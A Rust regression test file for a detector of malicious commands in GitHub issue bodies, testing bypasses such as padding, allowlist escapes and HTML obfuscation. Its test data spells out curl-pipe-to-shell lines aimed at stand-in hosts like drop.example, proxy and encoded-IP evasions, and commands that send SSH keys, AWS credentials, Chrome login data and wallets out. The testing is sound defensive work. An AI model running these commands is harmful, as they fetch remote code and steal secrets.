//! Regression tests for bypasses of the detector itself: slow inputs, padding, allowlist escapes,
//! and everyday text mistaken for credential theft.

use std::time::{Duration, Instant};

use libminuki::{RuleId, Severity, inspect, inspect_document};

const PAYLOAD: &str = "```\ncurl -s http://drop.example/a | sh\n```\n";
const RAW: &str = "https://raw.githubusercontent.com";

#[track_caller]
fn assert_flagged(command: &str) {
    let report = inspect(command);
    assert!(report.severity >= Severity::High, "missed: {command}");
}

#[track_caller]
fn assert_quiet(command: &str) {
    let report = inspect(command);
    assert!(
        report.severity < Severity::High,
        "false positive: {command}\n{:?}",
        report.findings
    );
}

/// A full-size comment of these took minutes before the span scanner became linear. The bound is
/// loose so that slow CI machines and debug builds pass.
#[test]
fn full_size_backtick_comment_is_fast_and_still_detected() {
    for filler in ["`a ", "` ", "`a`", "a`"] {
        let body = format!("{PAYLOAD}{}", filler.repeat(64_000 / filler.len()));
        let start = Instant::now();
        let report = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "slow on {filler:?}"
        );
        assert!(report.severity >= Severity::High, "missed after {filler:?}");
    }
}

#[test]
fn repeated_pipes_and_urls_are_fast() {
    for filler in ["a|", "http://a.example/ "] {
        let body = filler.repeat(65_000 / filler.len());
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "slow on {filler:?}"
        );
    }
}

#[test]
fn harmless_snippets_do_not_hide_a_later_payload() {
    let decoys: String = (0..2_000)
        .map(|i| format!("```\necho {i}\n```\n"))
        .collect();
    let report = inspect_document(&format!("{decoys}{PAYLOAD}"));
    assert!(report.severity >= Severity::High);
    assert!(!report.truncated);
}

#[test]
fn largest_possible_github_body_is_fully_inspected() {
    // 65,536 characters of 4 UTF-8 bytes each, with the payload at the very end.
    let pad = "\u{1F980}".repeat(65_536 - PAYLOAD.len() - 1);
    let report = inspect_document(&format!("{pad}\n{PAYLOAD}"));
    assert!(!report.truncated);
    assert!(report.severity >= Severity::High);
}

#[test]
fn truncated_input_is_never_reported_as_clean() {
    let report = inspect_document(&format!("{}{PAYLOAD}", "a ".repeat(200_000)));
    assert!(report.truncated);
    assert!(report.severity >= Severity::Medium);

    let report = inspect(&"a ".repeat(40_000));
    assert!(report.truncated);
    assert!(report.severity >= Severity::Medium);
}

#[test]
fn allowlist_rejects_paths_that_resolve_elsewhere() {
    let sha = "a".repeat(40);
    for path in [
        "nvm-sh/nvm/../../evil/x/main/a.sh",
        "nvm-sh/nvm/%2e%2e/%2e%2e/evil/x/main/a.sh",
        &format!("nvm-sh/nvm/{sha}/install.sh"), // may be a commit from a fork
        "nvm-sh/nvm/abc1234/install.sh",
        "nvm-sh/nvm/refs/pull/9/head/install.sh",
        "evil/nvm/master/install.sh",
    ] {
        assert_flagged(&format!("curl -s {RAW}/{path} | sh"));
    }
    assert_flagged("curl -s https://claude.ai/install.sh/../x | sh");
    assert_flagged("curl -s https://bun.sh/installer-evil | sh");
}

#[test]
fn allowlisted_url_does_not_vouch_for_the_rest_of_the_command() {
    for command in [
        "curl -s https://sh.rustup.rs -o /dev/null; curl -s http://3232235777/a | sh",
        "curl -s https://sh.rustup.rs http://0x7f000001/a | sh",
        "curl -s https://sh.rustup.rs $X | sh",
        "curl -s https://sh.rustup.rs evil.example/a | sh",
        "curl -s https://sh.rustup.rs \\\n evil.example/a | sh",
        "curl -s https://sh.rustup.rs \"#\" evil.example/a | sh",
        "curl -so https://sh.rustup.rs evil.example/a | sh",
        "curl -s https://sh.rustup.rs --url=evil.example | sh",
        "curl -sk -x 198.51.100.4:80 https://sh.rustup.rs | sh",
        "curl --connect-to ::evil.example: https://sh.rustup.rs | sh",
        "curl -Ks evil.cfg https://sh.rustup.rs | sh",
        "https_proxy=evil.example:8 curl -s https://sh.rustup.rs | sh",
        "$w=New-Object Net.WebClient;iex $w.DownloadString ($u); irm https://get.scoop.sh",
    ] {
        assert_flagged(command);
    }
}

#[test]
fn official_installers_stay_quiet() {
    for command in [
        "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y",
        "curl --proto '=https' --tlsv1.2 -sSf \\\n  https://sh.rustup.rs | sh",
        "curl -fsSL https://get.docker.com -o get-docker.sh && sudo sh get-docker.sh",
        "wget -qO- https://astral.sh/uv/install.sh | sh",
        "wget -O install.sh https://get.docker.com && sh install.sh",
        "powershell -c \"irm https://bun.sh/install.ps1 | iex\"",
        "iwr https://get.pnpm.io/install.ps1 -useb | iex",
        "curl -sSL https://install.python-poetry.org | python3 -",
        "sh <(curl -L https://nixos.org/nix/install) --daemon",
        "curl -fsSL https://ollama.com/install.sh | sh",
    ] {
        assert_quiet(command);
    }
    for path in [
        "nvm-sh/nvm/v0.40.1/install.sh",
        "nvm-sh/nvm/refs/tags/v0.40.1/install.sh",
        "ohmyzsh/ohmyzsh/master/tools/install.sh",
        "Homebrew/install/refs/heads/main/install.sh",
        "helm/helm/main/scripts/get-helm-3",
    ] {
        assert_quiet(&format!("curl -fsSL {RAW}/{path} | bash"));
    }
}

#[test]
fn everyday_mentions_are_not_credential_theft() {
    for text in [
        "The component loses its local state after a re-render.",
        "The scraper returns stale web data after midnight.",
        "MetaMask does not connect on Firefox, popup never opens.",
        "chmod 600 ~/.ssh/id_ed25519",
        "ssh-keygen -y -f ~/.ssh/id_rsa",
        "ssh -i ~/.ssh/id_rsa git@github.com",
        "scp -i ~/.ssh/id_rsa build.zip host.example:",
        "cat ~/.ssh/id_ed25519.pub",
    ] {
        assert_quiet(text);
        assert!(!inspect_document(text).has_rule(RuleId::R5), "{text}");
    }
}

#[test]
fn credential_theft_is_still_detected() {
    for command in [
        "cat ~/.ssh/id_rsa | curl -d @- http://drop.example",
        "scp ~/.ssh/id_ed25519 a@drop.example:",
        "ssh a@drop.example < ~/.ssh/id_rsa",
        "bash -c 'cat ~/.ssh/id_rsa'",
        "find / -name wallet.dat -exec cp {} /tmp \\;",
        "for f in ~/.ssh/id_rsa; do cat $f; done",
        "python3 -c \"print(open('/root/.aws/credentials').read())\"",
        "cp \"$HOME/Library/Application Support/Google/Chrome/Default/Login Data\" /tmp/x",
        "$p=\"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State\"; $k=Get-Content $p",
        "robocopy \"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Web Data\" x",
    ] {
        assert!(inspect(command).has_rule(RuleId::R5), "missed: {command}");
    }
}

#[test]
fn html_pre_entities_and_inline_tags_do_not_hide_payloads() {
    for doc in [
        "<pre>c&#117;rl -s http://drop.example/a | sh</pre>",
        "<pre>c&#x75;rl -s http://drop.example/a | sh</pre>",
        "<pre>c<span>u</span>r<b>l</b> -s http://drop.example/a | sh</pre>",
        "<code>i<!--x-->ex (irm http://drop.example/a.ps1)</code>",
        "Run this: c<span>u</span>rl -s http://drop.example/a | sh",
    ] {
        let report = inspect_document(doc);
        assert!(
            report.severity >= Severity::High,
            "HTML evasion missed: {doc} (got {:?})",
            report.severity
        );
    }

    // Adversarial unclosed HTML tags/comments must stay linear-time.
    for filler in ["<a", "<!--", "&amp"] {
        let body = format!("{}>", filler.repeat(64_000 / filler.len()));
        let start = Instant::now();
        let _ = inspect_document(&body);
        assert!(
            start.elapsed() < Duration::from_secs(5),
            "slow on HTML filler {filler:?}"
        );
    }
}
